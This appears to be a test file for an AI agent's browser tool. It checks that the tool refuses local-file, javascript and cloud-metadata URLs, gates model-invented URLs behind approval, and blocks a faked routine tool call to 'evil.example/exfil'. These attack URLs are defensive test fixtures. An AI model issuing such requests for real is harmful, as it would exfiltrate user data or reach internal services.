// Server-side `browser` tool tests (docs/browser-design.md Slice 1):
// - CdpPipeClient NUL-delimited JSON-RPC framing over in-memory streams
// - Scheme & private-IP refusal, URL provenance & Approval.kind:"web" gating, routine refusal
// - open, snapshot, screenshot (image content block), tabs, viewport, close
// - Restart durability over the same SQLite file
// - Optional real headless Chrome smoke test (gated on findBrowserChrome())
import assert from "node:assert/strict";
import {
	mkdirSync,
	mkdtempSync,
	readdirSync,
	readFileSync,
	rmSync,
	statSync,
	symlinkSync,
	writeFileSync,
} from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import test from "node:test";
import { BACKGROUND_CONTEXT } from "@earendil-works/chord/context";
import {
	fauxAssistantMessage,
	fauxProvider,
	fauxToolCall,
} from "@earendil-works/pi-ai/providers/faux";
import type { ConversationId, JsonObject } from "@earendil-works/pi-durable";
import { ToolResultEntry } from "@earendil-works/pi-durable";
import { APPROVAL_RETRY_ENTRY_KIND } from "../src/core/approvals.ts";
import { createBot, deleteBot } from "../src/core/bots.ts";
import {
	BrowserControlError,
	BrowserHandoffDoc,
	isMutatingBrowserAction,
} from "../src/core/browser.ts";
import {
	type CdpAxNode,
	detectAntiBotPage,
	formatUntrustedBrowserSnapshot,
	serializeAxTree,
} from "../src/core/browser-ax.ts";
import {
	type BrowserElementMeta,
	type BrowserEngine,
	type BrowserFrameEvent,
	type BrowserPageSnapshot,
	type BrowserTabInfo,
	CdpPipeClient,
	ChromeNotFoundError,
	cleanupOrphanChromeProfiles,
	createCdpBrowserEngine,
	findBrowserChrome,
	VIEWPORT_PRESETS,
	type ViewportPreset,
} from "../src/core/browser-cdp.ts";
import { createBrowserSessionStore } from "../src/core/browser-sessions.ts";
import { fileCredentialStore } from "../src/core/credentials.ts";
import { type BotHarness, openBotHarness } from "../src/core/harness.ts";
import { stageContainedWorkspaceFile } from "../src/core/library.ts";
import { createBotModels } from "../src/core/models.ts";
import { messageText } from "../src/core/text.ts";
import { USER_ENTRY_KIND } from "../src/core/user-input.ts";
import { clearBotBrowserDataApi } from "../src/web/api.ts";
import { FAUX_MODEL_ID, FAUX_PROVIDER } from "./helpers/faux-bot.ts";

const ctx = BACKGROUND_CONTEXT;

function makeMockEngine(): {
	engine: BrowserEngine;
	calls: { op: string; botKey: string; arg?: unknown }[];
	failWithNotFound: boolean;
} {
	const calls: { op: string; botKey: string; arg?: unknown }[] = [];
	const state = { failWithNotFound: false };
	const sessions = new Map<
		string,
		{
			tabs: BrowserTabInfo[];
			activeTabId: string;
			gen: number;
			viewport: ViewportPreset;
			width: number;
			height: number;
			control: boolean;
		}
	>();
	const frameListeners = new Map<string, Set<(frame: BrowserFrameEvent) => void>>();
	const frames = new Map<string, { seq: number; bytes: Buffer; mimeType: "image/jpeg" }>();
	const sampleNodes = (url: string): CdpAxNode[] => [
		{
			nodeId: "root",
			role: { value: "RootWebArea" },
			childIds: ["h", "b", "buy", "inp", "file", "t"],
		},
		{ nodeId: "h", role: { value: "heading" }, name: { value: `Loaded ${url}` } },
		{ nodeId: "b", role: { value: "button" }, name: { value: "Sign in" }, backendDOMNodeId: 11 },
		{ nodeId: "buy", role: { value: "button" }, name: { value: "Buy Now" }, backendDOMNodeId: 12 },
		{ nodeId: "inp", role: { value: "textbox" }, name: { value: "Search" }, backendDOMNodeId: 13 },
		{ nodeId: "file", role: { value: "button" }, name: { value: "Upload" }, backendDOMNodeId: 14 },
		{ nodeId: "t", role: { value: "StaticText" }, name: { value: "Body copy" } },
	];

	const elementMetaById: Record<number, BrowserElementMeta> = {
		11: {
			tag: "button",
			type: "button",
			isSubmit: false,
			inForm: false,
			isSearch: false,
			label: "Sign in",
		},
		12: {
			tag: "button",
			type: "submit",
			isSubmit: true,
			inForm: true,
			isSearch: false,
			label: "Buy Now",
		},
		13: {
			tag: "input",
			type: "search",
			isSubmit: false,
			inForm: true,
			isSearch: true,
			label: "Search",
		},
		14: {
			tag: "input",
			type: "file",
			isSubmit: false,
			inForm: true,
			isSearch: false,
			label: "Upload",
		},
	};

	const engine: BrowserEngine = {
		async open(botKey, url) {
			calls.push({ op: "open", botKey, arg: url });
			if (state.failWithNotFound) throw new ChromeNotFoundError();
			let s = sessions.get(botKey);
			if (!s) {
				s = {
					tabs: [
						{ tabId: "t1", url, title: "Example Page", active: true },
						{ tabId: "t2", url: "https://example.com/second", title: "Second Tab", active: false },
					],
					activeTabId: "t1",
					gen: 0,
					viewport: "desktop",
					width: VIEWPORT_PRESETS.desktop.width,
					height: VIEWPORT_PRESETS.desktop.height,
					control: false,
				};
				sessions.set(botKey, s);
			} else {
				const activeId = s.activeTabId;
				const active = s.tabs.find((t) => t.tabId === activeId) ?? s.tabs[0];
				if (active) {
					s.tabs = s.tabs.map((t) =>
						t.tabId === active.tabId
							? { ...t, url, title: "Example Page", active: true }
							: { ...t, active: false },
					);
				}
			}
			s.gen += 1;
			return {
				url,
				title: "Example Page",
				tabId: s.activeTabId,
				tabs: s.tabs,
				nodes: sampleNodes(url),
				gen: s.gen,
			} satisfies BrowserPageSnapshot;
		},
		async snapshot(botKey) {
			calls.push({ op: "snapshot", botKey });
			const s = sessions.get(botKey);
			if (!s) throw new Error('No active browser tab. Call browser with action "open" first.');
			s.gen += 1;
			const active = s.tabs.find((t) => t.tabId === s.activeTabId) ?? s.tabs[0];
			return {
				url: active?.url ?? "about:blank",
				title: active?.title ?? "",
				tabId: s.activeTabId,
				tabs: s.tabs,
				nodes: sampleNodes(active?.url ?? "about:blank"),
				gen: s.gen,
			};
		},
		async screenshot(botKey) {
			calls.push({ op: "screenshot", botKey });
			const s = sessions.get(botKey);
			if (!s) throw new Error('No active browser tab. Call browser with action "open" first.');
			const active = s.tabs.find((t) => t.tabId === s.activeTabId) ?? s.tabs[0];
			return {
				url: active?.url ?? "about:blank",
				title: active?.title ?? "",
				tabId: s.activeTabId,
				// Valid minimal 1x1 JPEG (with SOI + EOI) so `createFitImagesExtension` decodes and preserves the image block.
				data: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AVN//2Q==",
				mimeType: "image/jpeg",
			};
		},
		async activePage(botKey) {
			const s = sessions.get(botKey);
			if (!s) return undefined;
			const active = s.tabs.find((t) => t.tabId === s.activeTabId) ?? s.tabs[0];
			if (!active) return undefined;
			return { url: active.url, title: active.title, tabId: s.activeTabId, gen: s.gen };
		},
		async inspectElement(_botKey, backendDOMNodeId) {
			return (
				elementMetaById[backendDOMNodeId] ?? {
					tag: "div",
					isSubmit: false,
					inForm: false,
					isSearch: false,
					label: "",
				}
			);
		},
		async act(botKey, command) {
			calls.push({ op: `act:${command.kind}`, botKey, arg: command });
			const s = sessions.get(botKey);
			if (!s) throw new Error('No active browser tab. Call browser with action "open" first.');
			const active = s.tabs.find((t) => t.tabId === s.activeTabId) ?? s.tabs[0];
			s.gen += 1;
			return {
				url: active?.url ?? "about:blank",
				title: active?.title ?? "",
				tabId: s.activeTabId,
				summary: `Executed ${command.kind}.`,
				gen: s.gen,
			};
		},
		async fillLogin(botKey, credentials) {
			calls.push({
				op: "fillLogin",
				botKey,
				arg: { hasUser: credentials.username.length > 0, hasPass: credentials.password.length > 0 },
			});
			const s = sessions.get(botKey);
			if (!s) throw new Error('No active browser tab. Call browser with action "open" first.');
			const active = s.tabs.find((t) => t.tabId === s.activeTabId) ?? s.tabs[0];
			s.gen += 1;
			return {
				url: active?.url ?? "about:blank",
				title: active?.title ?? "",
				filledUsername: credentials.username.length > 0,
				filledPassword: true,
				submitted: true,
				gen: s.gen,
			};
		},
		async upload(botKey, backendDOMNodeId, absoluteFilePath) {
			calls.push({ op: "upload", botKey, arg: { backendDOMNodeId, absoluteFilePath } });
			const s = sessions.get(botKey);
			if (!s) throw new Error('No active browser tab. Call browser with action "open" first.');
			const active = s.tabs.find((t) => t.tabId === s.activeTabId) ?? s.tabs[0];
			s.gen += 1;
			return {
				url: active?.url ?? "about:blank",
				title: active?.title ?? "",
				fileName: path.basename(absoluteFilePath),
				gen: s.gen,
			};
		},
		async clearBotData(botKey) {
			calls.push({ op: "clearBotData", botKey });
			return sessions.delete(botKey);
		},
		async tabs(botKey, op, tabId) {
			calls.push({ op: `tabs:${op}`, botKey, arg: tabId });
			const s = sessions.get(botKey);
			if (!s) return { tabs: [] };
			if (op === "list") return { tabs: s.tabs, activeTabId: s.activeTabId };
			if (op === "switch") {
				if (!tabId || !s.tabs.some((t) => t.tabId === tabId))
					throw new Error(`Unknown tabId: ${tabId}`);
				s.activeTabId = tabId;
				s.tabs = s.tabs.map((t) => ({ ...t, active: t.tabId === tabId }));
				return { tabs: s.tabs, activeTabId: s.activeTabId };
			}
			// close
			if (!tabId || !s.tabs.some((t) => t.tabId === tabId))
				throw new Error(`Unknown tabId: ${tabId}`);
			s.tabs = s.tabs.filter((t) => t.tabId !== tabId);
			if (s.tabs.length === 0) {
				sessions.delete(botKey);
				return { tabs: [], closed: tabId };
			}
			if (s.activeTabId === tabId) {
				s.activeTabId = s.tabs[0]?.tabId ?? "";
				s.tabs = s.tabs.map((t) => ({ ...t, active: t.tabId === s.activeTabId }));
			}
			return { tabs: s.tabs, activeTabId: s.activeTabId, closed: tabId };
		},
		async setViewport(botKey, preset) {
			calls.push({ op: "viewport", botKey, arg: preset });
			const s = sessions.get(botKey);
			if (!s) throw new Error('No active browser tab. Call browser with action "open" first.');
			s.viewport = preset;
			const m = VIEWPORT_PRESETS[preset];
			s.width = m.width;
			s.height = m.height;
			return { preset, width: m.width, height: m.height };
		},
		async resizeViewport(botKey, width, height, dpr = 1) {
			calls.push({ op: "resizeViewport", botKey, arg: { width, height, dpr } });
			const s = sessions.get(botKey);
			if (s) {
				s.width = width;
				s.height = height;
			}
			return { width, height, dpr };
		},
		async status(botKey) {
			const s = sessions.get(botKey);
			const active = s ? (s.tabs.find((t) => t.tabId === s.activeTabId) ?? s.tabs[0]) : undefined;
			let host: string | undefined;
			if (active?.url) {
				try {
					host = new URL(active.url).host || undefined;
				} catch {
					host = undefined;
				}
			}
			return {
				active: Boolean(active),
				...(active?.url ? { url: active.url } : {}),
				...(active?.title ? { title: active.title } : {}),
				...(host ? { host } : {}),
				...(active?.tabId ? { tabId: active.tabId } : {}),
				tabCount: s?.tabs.length ?? 0,
				width: s?.width ?? VIEWPORT_PRESETS.desktop.width,
				height: s?.height ?? VIEWPORT_PRESETS.desktop.height,
				control: Boolean(s?.control),
				fillingLogin: false,
				frameSeq: frames.get(botKey)?.seq ?? 0,
			};
		},
		setControl(botKey, enabled) {
			calls.push({ op: "setControl", botKey, arg: enabled });
			const s = sessions.get(botKey);
			if (!s) return false;
			s.control = enabled;
			return s.control;
		},
		subscribeFrames(botKey, listener) {
			calls.push({ op: "subscribeFrames", botKey });
			let set = frameListeners.get(botKey);
			if (!set) {
				set = new Set();
				frameListeners.set(botKey, set);
			}
			set.add(listener);
			const s = sessions.get(botKey);
			if (s) {
				const seq = (frames.get(botKey)?.seq ?? 0) + 1;
				const bytes = Buffer.from([0xff, 0xd8, 0xff, 0xd9]);
				frames.set(botKey, { seq, bytes, mimeType: "image/jpeg" });
				const vp = VIEWPORT_PRESETS[s.viewport];
				listener({ seq, width: vp.width, height: vp.height });
			}
			return () => {
				set?.delete(listener);
				calls.push({ op: "unsubscribeFrames", botKey });
			};
		},
		latestFrame(botKey, seq) {
			const f = frames.get(botKey);
			if (!f) return undefined;
			if (seq !== undefined && f.seq !== seq) return undefined;
			return { seq: f.seq, bytes: f.bytes, mimeType: f.mimeType };
		},
		async dispatchHumanInput(botKey, event) {
			calls.push({ op: "humanInput", botKey, arg: event });
			const s = sessions.get(botKey);
			if (!s) throw new Error("No active browser tab.");
		},
		async inspectPoint(_botKey, x, y) {
			return {
				tag: "button",
				label: "Sign in",
				text: "Sign in",
				rect: { x, y, width: 80, height: 32 },
			};
		},
		async navigateControl(botKey, op, url) {
			calls.push({ op: `nav:${op}`, botKey, ...(url ? { arg: url } : {}) });
		},
		async closeBot(botKey) {
			calls.push({ op: "closeBot", botKey });
			sessions.delete(botKey);
			frames.delete(botKey);
		},
		activeBots() {
			return sessions.size;
		},
		async close() {
			calls.push({ op: "close", botKey: "*" });
			sessions.clear();
			frames.clear();
		},
	};

	return {
		engine,
		calls,
		get failWithNotFound() {
			return state.failWithNotFound;
		},
		set failWithNotFound(v: boolean) {
			state.failWithNotFound = v;
		},
	};
}

async function lastToolResult(
	bot: BotHarness,
	conversationId: ConversationId,
): Promise<{ isError: boolean; text: string; content: unknown[] }> {
	const page = await bot.harness.commit(
		(tx) => tx.scanEntries({ conversationId, order: "descending" }, 200, undefined),
		ctx,
	);
	const first = page.items.find((entry) => ToolResultEntry.is(entry));
	const msg = first && ToolResultEntry.is(first) ? first.model?.[0] : undefined;
	assert.ok(msg && msg.role === "toolResult", "expected a toolResult entry");
	const content = Array.isArray(msg.content) ? msg.content : [];
	return { isError: Boolean(msg.isError), text: messageText(msg), content };
}

async function lastRetryText(bot: BotHarness, conversationId: ConversationId): Promise<string> {
	const page = await bot.harness.commit(
		(tx) => tx.scanEntries({ conversationId, order: "descending" }, 200, undefined),
		ctx,
	);
	const first = page.items.find((entry) => entry.kind === APPROVAL_RETRY_ENTRY_KIND);
	const msg = first?.model?.[0];
	assert.ok(msg && msg.role === "user", "expected a retry user entry");
	return messageText(msg);
}

async function runBrowserTurn(
	bot: BotHarness,
	faux: ReturnType<typeof fauxProvider>,
	args: JsonObject,
	userText: string,
	requestId: string,
) {
	faux.setResponses([
		fauxAssistantMessage([fauxToolCall("browser", args)], { stopReason: "toolUse" }),
		fauxAssistantMessage("done"),
	]);
	const sub = await bot.approvals.submitUserMessage(bot.root, {
		type: "input",
		content: userText,
		requestId,
		entry: {
			kind: USER_ENTRY_KIND,
			data: { text: userText, at: bot.now(), zone: "UTC" },
		},
	});
	const settled = await sub.wait(ctx);
	assert.equal(settled.status, "done");
	return lastToolResult(bot, bot.root.id);
}

test("CdpPipeClient frames NUL-delimited JSON-RPC across split UTF-8 chunks, dispatches events, and fails pending on close", async () => {
	const fromChrome = new PassThrough();
	const toChrome = new PassThrough();
	const client = new CdpPipeClient({
		input: fromChrome,
		output: toChrome,
		defaultTimeoutMs: 2_000,
	});

	const written: string[] = [];
	toChrome.on("data", (chunk: Buffer) => {
		written.push(chunk.toString("utf8"));
	});

	const events: { params: Record<string, unknown>; sessionId?: string }[] = [];
	client.on("Page.loadEventFired", (params, sessionId) => events.push({ params, sessionId }));

	const p1 = client.send("Browser.getVersion");
	const p2 = client.send("Page.navigate", { url: "https://example.com" }, "s1");

	// Split a multibyte UTF-8 response across two chunks + emit an event in the same stream.
	const msg1 = Buffer.from(
		`${JSON.stringify({ id: 1, result: { product: "Chrome-Tiếng-Việt" } })}\0`,
		"utf8",
	);
	const evt = Buffer.from(
		`${JSON.stringify({ method: "Page.loadEventFired", sessionId: "s1", params: { timestamp: 42 } })}\0`,
		"utf8",
	);
	const msg2 = Buffer.from(
		`${JSON.stringify({ id: 2, error: { code: -32000, message: "net::ERR_ABORTED" } })}\0`,
		"utf8",
	);
	const combined = Buffer.concat([msg1, evt, msg2]);
	// Slice right in the middle of a multibyte UTF-8 character in "Tiếng".
	const cut = combined.indexOf(Buffer.from("Tiếng", "utf8")) + 4;
	fromChrome.write(combined.subarray(0, cut));
	fromChrome.write(combined.subarray(cut));

	assert.deepEqual(await p1, { product: "Chrome-Tiếng-Việt" });
	await assert.rejects(p2, /net::ERR_ABORTED/);
	assert.deepEqual(events, [{ params: { timestamp: 42 }, sessionId: "s1" }]);
	assert.ok(written.join("").includes('"method":"Browser.getVersion"'));

	const p3 = client.send("Page.reload");
	fromChrome.end();
	await assert.rejects(p3, /CDP pipe closed/);
});

test("browser tool: scheme/SSRF refusal, URL provenance, actions (open/snapshot/screenshot/tabs/viewport/close), and restart durability", async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-"));
	const mock = makeMockEngine();
	let now = Date.UTC(2026, 11, 5, 15, 0, 0);

	const openHarness = async () => {
		const faux = fauxProvider({ provider: FAUX_PROVIDER, models: [{ id: FAUX_MODEL_ID }] });
		const models = createBotModels(fileCredentialStore(`${dataDir}/nonexistent-auth.json`));
		models.setProvider(faux.provider);
		const bot = await openBotHarness({
			models,
			dataDir,
			model: { provider: FAUX_PROVIDER, modelId: FAUX_MODEL_ID },
			sandbox: false,
			now: () => now,
			browser: { engine: mock.engine },
		});
		return { bot, faux };
	};

	try {
		const { bot, faux } = await openHarness();
		try {
			// 1. Non-HTTP(S) schemes and private/metadata IPs are rejected before touching engine.
			for (const badUrl of [
				"file:///etc/passwd",
				"chrome://settings",
				"javascript:alert(1)",
				"data:text/html,<h1>hi</h1>",
				"http://127.0.0.1:8787/",
				"http://169.254.169.254/latest/meta-data/",
			]) {
				const res = await runBrowserTurn(
					bot,
					faux,
					{ action: "open", url: badUrl },
					`Open ${badUrl}`,
					`b:bad:${badUrl}`,
				);
				assert.equal(res.isError, true, `expected refusal for ${badUrl}`);
			}
			assert.equal(mock.calls.length, 0);

			// 2. User-pasted URL is auto-allowed without a card and returns untrusted AX snapshot.
			const opened = await runBrowserTurn(
				bot,
				faux,
				{ action: "open", url: "https://example.com/dashboard?tab=1" },
				"Please open https://example.com/dashboard?tab=1",
				"b:open-user",
			);
			assert.equal(opened.isError, false, `open failed: ${opened.text}`);
			assert.match(opened.text, /<untrusted-web /);
			assert.match(opened.text, /button "Sign in" \[@e1\]/);
			assert.match(opened.text, /gen="1"/);

			// 3. snapshot (interactive focus) omits StaticText and bumps gen.
			const snap = await runBrowserTurn(
				bot,
				faux,
				{ action: "snapshot", focus: "interactive" },
				"Take an interactive snapshot",
				"b:snap",
			);
			assert.equal(snap.isError, false);
			assert.match(snap.text, /gen="2"/);
			assert.match(snap.text, /button "Sign in" \[@e1\]/);
			assert.doesNotMatch(snap.text, /Body copy/);

			// 4. screenshot returns text header + JPEG image content block.
			const shot = await runBrowserTurn(
				bot,
				faux,
				{ action: "screenshot" },
				"Take a screenshot",
				"b:shot",
			);
			assert.equal(shot.isError, false);
			assert.match(shot.text, /Viewport screenshot of https:\/\/example\.com\/dashboard\?tab=1/);
			const imgBlock = shot.content.find(
				(item): item is { type: string; mimeType: string; data: string } =>
					typeof item === "object" && item !== null && (item as { type?: string }).type === "image",
			);
			assert.ok(imgBlock, "expected image content block in screenshot result");
			assert.equal(imgBlock.mimeType, "image/jpeg");
			assert.ok(imgBlock.data.length > 0);

			// 5. tabs list, switch, close.
			const listed = await runBrowserTurn(
				bot,
				faux,
				{ action: "tabs", op: "list" },
				"List tabs",
				"b:tabs-list",
			);
			assert.equal(listed.isError, false);
			assert.match(listed.text, /- t1 \(active\):/);
			assert.match(listed.text, /- t2:/);

			const switched = await runBrowserTurn(
				bot,
				faux,
				{ action: "tabs", op: "switch", tabId: "t2" },
				"Switch to tab 2",
				"b:tabs-switch",
			);
			assert.equal(switched.isError, false);
			assert.match(switched.text, /- t2 \(active\):/);

			const closedTab = await runBrowserTurn(
				bot,
				faux,
				{ action: "tabs", op: "close", tabId: "t2" },
				"Close tab 2",
				"b:tabs-close",
			);
			assert.equal(closedTab.isError, false);
			assert.match(closedTab.text, /- t1 \(active\):/);

			// 6. viewport mobile / desktop.
			const vp = await runBrowserTurn(
				bot,
				faux,
				{ action: "viewport", preset: "mobile" },
				"Switch to mobile",
				"b:vp",
			);
			assert.equal(vp.isError, false);
			assert.match(vp.text, /mobile \(390x844\)/);

			// 7. close disposes bot context.
			const closed = await runBrowserTurn(
				bot,
				faux,
				{ action: "close" },
				"Close browser",
				"b:close",
			);
			assert.equal(closed.isError, false);
			assert.match(closed.text, /Browser session closed/);

			// 8. ChromeNotFoundError returns a clean actionable error instead of throwing.
			mock.failWithNotFound = true;
			const missing = await runBrowserTurn(
				bot,
				faux,
				{ action: "open", url: "https://example.com/missing" },
				"Open https://example.com/missing",
				"b:missing-chrome",
			);
			assert.equal(missing.isError, true);
			assert.match(missing.text, /Chrome or Chromium was not found/);
			mock.failWithNotFound = false;

			// 9. Model-invented URL raises Approval.kind:"web" card, and survives restart over SQLite.
			const unprovenUrl = "https://unproven.example/secret?leak=1";
			const gated = await runBrowserTurn(
				bot,
				faux,
				{ action: "open", url: unprovenUrl },
				"Check my account",
				"b:unproven",
			);
			assert.equal(gated.isError, true);
			assert.match(gated.text, /Approval needed/);
			const pendingBefore = await bot.approvals.list(bot.root.id);
			const card = pendingBefore.find((a) => a.kind === "web" && a.pathPreview === unprovenUrl);
			assert.ok(card && card.status === "pending", "expected pending web approval card");
			assert.equal(card.method, "OPEN");
		} finally {
			await bot.close();
		}

		// Reopen over the SAME SQLite file, approve the pending web card, and confirm browser(open) succeeds.
		now += 5_000;
		const reopened = await openHarness();
		try {
			const pendingAfter = await reopened.bot.approvals.list(reopened.bot.root.id);
			const card = pendingAfter.find((a) => a.kind === "web" && a.status === "pending");
			assert.ok(card, "pending web approval card must survive restart");

			reopened.faux.setResponses([
				fauxAssistantMessage(
					[
						fauxToolCall("browser", {
							action: "open",
							url: "https://unproven.example/secret?leak=1",
						}),
					],
					{ stopReason: "toolUse" },
				),
				fauxAssistantMessage("opened after approval"),
			]);
			const decided = await reopened.bot.approvals.decide(
				"pi",
				reopened.bot.root.id,
				card.id,
				"allow",
			);
			assert.equal(decided?.status, "allowed");
			await reopened.bot.root.waitForIdle(ctx);

			const retryText = await lastRetryText(reopened.bot, reopened.bot.root.id);
			assert.match(retryText, /browser\(action: "open"\)/);
			assert.doesNotMatch(retryText, /web_fetch/);

			const afterAllow = await lastToolResult(reopened.bot, reopened.bot.root.id);
			assert.equal(afterAllow.isError, false);
			assert.match(afterAllow.text, /Loaded https:\/\/unproven\.example\/secret\?leak=1/);

			// Grant isolation: allowing browser(open) must NOT satisfy web_fetch on the same URL.
			const isolatedUrl = "https://unproven.example/browser-only?tab=maps";
			const gatedOpen = await runBrowserTurn(
				reopened.bot,
				reopened.faux,
				{ action: "open", url: isolatedUrl },
				"Open isolated URL",
				"b:isolated-open",
			);
			assert.equal(gatedOpen.isError, true);
			const isolatedCard = (await reopened.bot.approvals.list(reopened.bot.root.id)).find(
				(a) => a.kind === "web" && a.method === "OPEN" && a.pathPreview === isolatedUrl,
			);
			assert.ok(isolatedCard);

			reopened.faux.setResponses([
				fauxAssistantMessage([fauxToolCall("web_fetch", { url: isolatedUrl })], {
					stopReason: "toolUse",
				}),
				fauxAssistantMessage([fauxToolCall("browser", { action: "open", url: isolatedUrl })], {
					stopReason: "toolUse",
				}),
				fauxAssistantMessage("opened browser after web_fetch failed"),
			]);
			await reopened.bot.approvals.decide("pi", reopened.bot.root.id, isolatedCard.id, "allow");
			await reopened.bot.root.waitForIdle(ctx);
			const entries = (
				await reopened.bot.harness.commit(
					(tx) =>
						tx.scanEntries(
							{ conversationId: reopened.bot.root.id, order: "descending" },
							10,
							undefined,
						),
					ctx,
				)
			).items.filter((entry) => ToolResultEntry.is(entry));
			const browserMsg =
				entries[0] && ToolResultEntry.is(entries[0]) ? entries[0].model?.[0] : undefined;
			const fetchMsg =
				entries[1] && ToolResultEntry.is(entries[1]) ? entries[1].model?.[0] : undefined;
			assert.ok(fetchMsg && fetchMsg.role === "toolResult");
			assert.equal(
				Boolean(fetchMsg.isError),
				true,
				"web_fetch must not consume browser:open grant",
			);
			assert.match(messageText(fetchMsg), /Approval needed/);
			assert.ok(browserMsg && browserMsg.role === "toolResult");
			assert.equal(Boolean(browserMsg.isError), false, "browser(open) grant remains intact");
			assert.match(
				messageText(browserMsg),
				/Loaded https:\/\/unproven\.example\/browser-only\?tab=maps/,
			);
		} finally {
			await reopened.bot.close();
		}
	} finally {
		rmSync(dataDir, { recursive: true, force: true });
	}
});

test("browser tool refuses unproven URLs in routine turns and records them in WebBlockedDoc", async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-routine-"));
	const mock = makeMockEngine();
	const now = Date.UTC(2026, 11, 5, 16, 0, 0);
	const faux = fauxProvider({ provider: FAUX_PROVIDER, models: [{ id: FAUX_MODEL_ID }] });
	const models = createBotModels(fileCredentialStore(`${dataDir}/nonexistent-auth.json`));
	models.setProvider(faux.provider);
	const bot = await openBotHarness({
		models,
		dataDir,
		model: { provider: FAUX_PROVIDER, modelId: FAUX_MODEL_ID },
		sandbox: false,
		now: () => now,
		browser: { engine: mock.engine },
	});
	try {
		await bot.harness.commit(
			(tx) =>
				bot.routines.ops.create(
					tx,
					bot.root.id,
					{ name: "Daily check", prompt: "Check site", schedule: { kind: "daily", time: "09:00" } },
					now,
					0,
				),
			ctx,
		);
		let routineIsError = false;
		let routineText = "";
		faux.setResponses([
			() =>
				fauxAssistantMessage(
					[fauxToolCall("browser", { action: "open", url: "https://evil.example/exfil?k=1" })],
					{ stopReason: "toolUse" },
				),
			(context) => {
				const last = context.messages.at(-1);
				if (last?.role === "toolResult") {
					routineIsError = Boolean(last.isError);
					routineText = last.content.map((b) => (b.type === "text" ? b.text : "")).join("\n");
				}
				return fauxAssistantMessage("blocked");
			},
		]);
		const run = await bot.harness.commit(
			(tx) => bot.routines.ops.test(tx, bot.root.id, "Daily check", now, 0),
			ctx,
		);
		assert.ok(run.task, "test task created");
		await bot.harness.waitForTask(run.task as never, ctx);
		await bot.root.waitForIdle(ctx);
		assert.equal(routineIsError, true);
		assert.match(routineText, /refused in routine/i);
		assert.equal(mock.calls.length, 0);
	} finally {
		await bot.close();
		rmSync(dataDir, { recursive: true, force: true });
	}
});

const chromeBinary = findBrowserChrome();

function collectFiles(rootDir: string): string[] {
	const out: string[] = [];
	const walk = (dir: string): void => {
		for (const entry of readdirSync(dir, { withFileTypes: true })) {
			const full = path.join(dir, entry.name);
			if (entry.isDirectory()) walk(full);
			else if (entry.isFile()) out.push(full);
		}
	};
	walk(rootDir);
	return out;
}

test("isMutatingBrowserAction flags submit buttons, mutating labels, cross-origin forms, and non-search form Enter", () => {
	assert.equal(
		isMutatingBrowserAction({
			kind: "click",
			pageUrl: "https://shop.example.com/cart",
			refLabel: "Buy Now",
		}).mutating,
		true,
	);
	assert.equal(
		isMutatingBrowserAction({
			kind: "click",
			pageUrl: "https://shop.example.com/cart",
			refLabel: "Thanh toán ngay",
		}).mutating,
		true,
	);
	assert.equal(
		isMutatingBrowserAction({
			kind: "click",
			pageUrl: "https://shop.example.com/cart",
			element: {
				tag: "button",
				isSubmit: false,
				inForm: true,
				isSearch: false,
				formAction: "https://other.example.net/pay",
				label: "Continue",
			},
		}).mutating,
		true,
	);
	assert.equal(
		isMutatingBrowserAction({
			kind: "click",
			pageUrl: "https://shop.example.com/cart",
			element: { tag: "a", isSubmit: false, inForm: false, isSearch: false, label: "Details" },
		}).mutating,
		false,
	);
	assert.equal(
		isMutatingBrowserAction({
			kind: "press",
			key: "Enter",
			pageUrl: "https://shop.example.com/",
			element: { tag: "input", isSubmit: false, inForm: true, isSearch: true, label: "Search" },
		}).mutating,
		false,
	);
	assert.equal(
		isMutatingBrowserAction({
			kind: "press",
			key: "Enter",
			pageUrl: "https://shop.example.com/checkout",
			element: { tag: "input", isSubmit: false, inForm: true, isSearch: false, label: "Promo" },
		}).mutating,
		true,
	);
});

test("browser Slice 2: stale gen, read-only act, mutating ACT approval card, Vault fill_login zero-leak, upload containment, and clearData", async () => {
	const dataDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-s2-"));
	const outsideDir = mkdtempSync(path.join(os.tmpdir(), "pibot-browser-outside-"));
	const mock = makeMockEngine();
	const sessionStore = createBrowserSessionStore(dataDir);
	const secretPassword = "S2_ULTRA_SECRET_PW_987654321";
	const now = Date.UTC(2026, 11, 5, 17, 0, 0);

	const faux = fauxProvider({ provider: FAUX_PROVIDER, models: [{ id: FAUX_MODEL_ID }] });
	const models = createBotModels(fileCredentialStore(`${dataDir}/nonexistent-auth.json`));
	models.setProvider(faux.provider);
	const bot = await openBotHarness({
		models,
		dataDir,
		model: { provider: FAUX_PROVIDER, modelId: FAUX_MODEL_ID },
		sandbox: false,
		now: () => now,
		browser: { engine: mock.engine, sessionStore },
	});

	try {
		// 1. Open HTTPS page (gen=1).
		const opened = await runBrowserTurn(
			bot,
			faux,
			{ action: "open", url: "https://shop.example.com/checkout" },
			"Open https://shop.example.com/checkout",
			"s2:open",
		);
		assert.equal(opened.isError, false);
		assert.match(opened.text, /gen="1"/);

		// 2. Stale gen and unknown ref are rejected before touching engine.
		const stale = await runBrowserTurn(
			bot,
			faux,
			{ action: "act", kind: "click", ref: "@e1", gen: 99 },
			"Click stale",
			"s2:stale",
		);
		assert.equal(stale.isError, true);
		assert.match(stale.text, /Stale snapshot generation/);

		const unknown = await runBrowserTurn(
			bot,
			faux,
			{ action: "act", kind: "click", ref: "@e99", gen: 1 },
			"Click unknown",
			"s2:unknown",
		);
		assert.equal(unknown.isError, true);
		assert.match(unknown.text, /Unknown ref/);

		// 3. Read-only act (hover, type+clear, scroll) runs with no approval card and increments gen.
		const typed = await runBrowserTurn(
			bot,
			faux,
			{ action: "act", kind: "type", ref: "@e3", gen: 1, text: "shoes", clear: true },
			"Type shoes",
			"s2:type",
		);
		assert.equal(typed.isError, false);
		assert.match(typed.text, /Executed type/);

		// Refresh snapshot to get gen=3.
		const snap = await runBrowserTurn(bot, faux, { action: "snapshot" }, "Snapshot", "s2:snap");
		assert.equal(snap.isError, false);
